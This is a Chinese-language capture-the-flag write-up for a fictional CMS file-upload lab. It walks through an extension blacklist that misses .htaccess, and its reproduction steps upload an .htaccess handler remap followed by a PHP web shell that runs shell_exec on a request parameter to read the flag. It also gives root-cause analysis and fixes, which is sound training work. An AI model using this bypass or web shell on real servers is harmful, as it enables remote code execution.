# WriteUp · 第 03 关 Folio CMS 插件配置

> 设计说明与解题记录，不进题面。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（内容管理系统） |
| 关卡 | 03 插件配置 |
| 栈 | PHP 8.3.35 / Apache 2.4.69（mod_php） |
| 镜像 | `upload-labs-next/folio-03:1` |
| 端口 | 容器 80，宿主 127.0.0.1:8083 |
| flag | `/flag`，由 `LAB_FLAG` 写入，权限 444 |
| 目录 | `systems/folio-cms/levels/03-plugin-config/` |

## 2. 环境与启动

```bash
cd systems/folio-cms/levels/03-plugin-config
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8083/healthz.php   # ok
bash checks/solve.sh                                  # 17 项断言
```

镜像基于 `php:8.3.35-apache`。docker/Dockerfile 为 `/var/www/html/plugins` 打开 `AllowOverride All`，这是本关成立的前提，也是现实里常见的插件目录配置。

## 3. 业务链路

1. `/index.php` 列出三个插件及启用状态，可启用/停用。
2. `/plugin.php?id=seo-toolkit` 显示插件版本、资源文件表、上传配置表单。
3. `POST /upload.php` 接收 `plugin` 与 `config`，保存到 `plugins/<id>/assets/`。
4. 资源表把每个文件链接到 `/plugins/<id>/assets/<name>`，点击即打开。

正常上传一份 `settings.json` 后，资源表出现该文件，直接访问返回 `application/json`。

## 4. 相关源码

`src/upload.php`：

```php
const BLOCKED_EXT = ['php', 'php3', 'php4', 'php5', 'phtml', 'pht', 'phar'];
...
$name = basename($file['name']);
$ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
if (in_array($ext, BLOCKED_EXT, true)) {
    back('id=' . $id . '&error=type');
}
$dir = __DIR__ . '/plugins/' . $id . '/assets';
if (!is_dir($dir)) { @mkdir($dir, 0775, true); }
move_uploaded_file($file['tmp_name'], $dir . '/' . $name);
```

`docker/Dockerfile`：

```dockerfile
RUN printf '<Directory /var/www/html/plugins>\n  AllowOverride All\n</Directory>\n' \
      > /etc/apache2/conf-available/folio-plugins.conf \
    && a2enconf folio-plugins
```

## 5. 根因

上传端只按**扩展名黑名单**拦截脚本，却允许任意其他扩展名和点文件；插件目录又开启了 `AllowOverride All`。攻击者先上传 `.htaccess` 把任意扩展名绑定到 PHP 处理器，再上传同目录的 `.lol` 文件，Apache 就会把它当 PHP 执行。

一句话：**黑名单没覆盖“会改变解析规则的配置文件”，而该目录又被允许覆盖服务器配置。**

## 6. 复现步骤

### 6.1 正常配置

```bash
printf '{"title":"SEO Toolkit","sitemap":true}\n' > settings.json
curl -i -F "plugin=seo-toolkit" -F "config=@settings.json" \
  http://127.0.0.1:8083/upload.php
# HTTP/1.1 302 Found
# Location: /plugin.php?id=seo-toolkit&saved=settings.json
```

### 6.2 投放解析规则

```bash
printf 'AddType application/x-httpd-php .lol\n' > .htaccess
curl -sS -o /dev/null -w '%{http_code}\n' \
  -F "plugin=seo-toolkit" -F "config=@.htaccess" \
  http://127.0.0.1:8083/upload.php          # 302
```

`.htaccess` 的 `pathinfo` 扩展名是 `htaccess`，不在黑名单里，`basename()` 又保留了开头的点。

### 6.3 上传脚本并执行

```bash
cat > theme.lol <<'PHP'
<?php echo "RCE:" . shell_exec($_REQUEST['c'] ?? 'id'); ?>
PHP
curl -sS -o /dev/null -w '%{http_code}\n' \
  -F "plugin=seo-toolkit" -F "config=@theme.lol" \
  http://127.0.0.1:8083/upload.php          # 302

curl -sS 'http://127.0.0.1:8083/plugins/seo-toolkit/assets/theme.lol?c=cat%20/flag'
# RCE:flag{...}
```

### 6.4 反例

```bash
curl -sS -o /dev/null -w '%{redirect_url}\n' \
  -F "plugin=seo-toolkit" -F "config=@theme.lol;filename=blocked.php" \
  http://127.0.0.1:8083/upload.php
# http://127.0.0.1:8083/plugin.php?id=seo-toolkit&error=type
curl -sS -o /dev/null -w '%{http_code}\n' \
  http://127.0.0.1:8083/plugins/seo-toolkit/assets/blocked.php   # 404
```

拒绝文案是「该配置类型不受支持。」，不说明依据，也不提服务器配置。

## 7. flag 获取与验证

`checks/solve.sh` 覆盖 17 项：正常 JSON 上传/列表/直链；`.htaccess` + `.lol` 执行读 flag；`.php` 拒绝且未落盘；错误页不提处理器；5 个页面关键词扫描；`down -v` 后重跑仍成立。

```bash
bash systems/folio-cms/levels/03-plugin-config/checks/solve.sh
```

## 8. 修复建议

1. 配置上传改为**扩展名白名单**（`json/ini/yaml/yml`），并拒绝点文件。
2. 上传目录关闭配置覆盖：`AllowOverride None`；关闭 `Options` 中的 `ExecCGI`。
3. 配置与可执行资源分目录存放，资源目录禁止任何脚本处理器。
4. 保存时重命名文件，校验 `finfo_file()` 的真实类型；对 JSON/YAML 做解析校验。
5. 插件安装包应由服务端签名/校验，而不是允许单个资源文件直接落地。

## 9. 与真实来源的差异声明

- 机制参考 upload-labs Pass-04/05 的 `.htaccess`/`.user.ini` 改写解析规则（报告 [40]）。
- 本实现只使用 `.htaccess`；`.user.ini` 只在 PHP-FPM/CGI 的每目录 INI 下生效，mod_php 下不成立，因此没有把它写成可用路径。
- Folio 是虚构 CMS，界面按 WordPress 后台的信息架构与视觉语言自建；没有复制 WordPress 代码、商标或素材。
- 本关不含 CVE，不声称复现某个真实产品。

## 10. 检测与防御视角

核对上传记录、存储文件和访问日志，确认业务操作与文件状态一致。
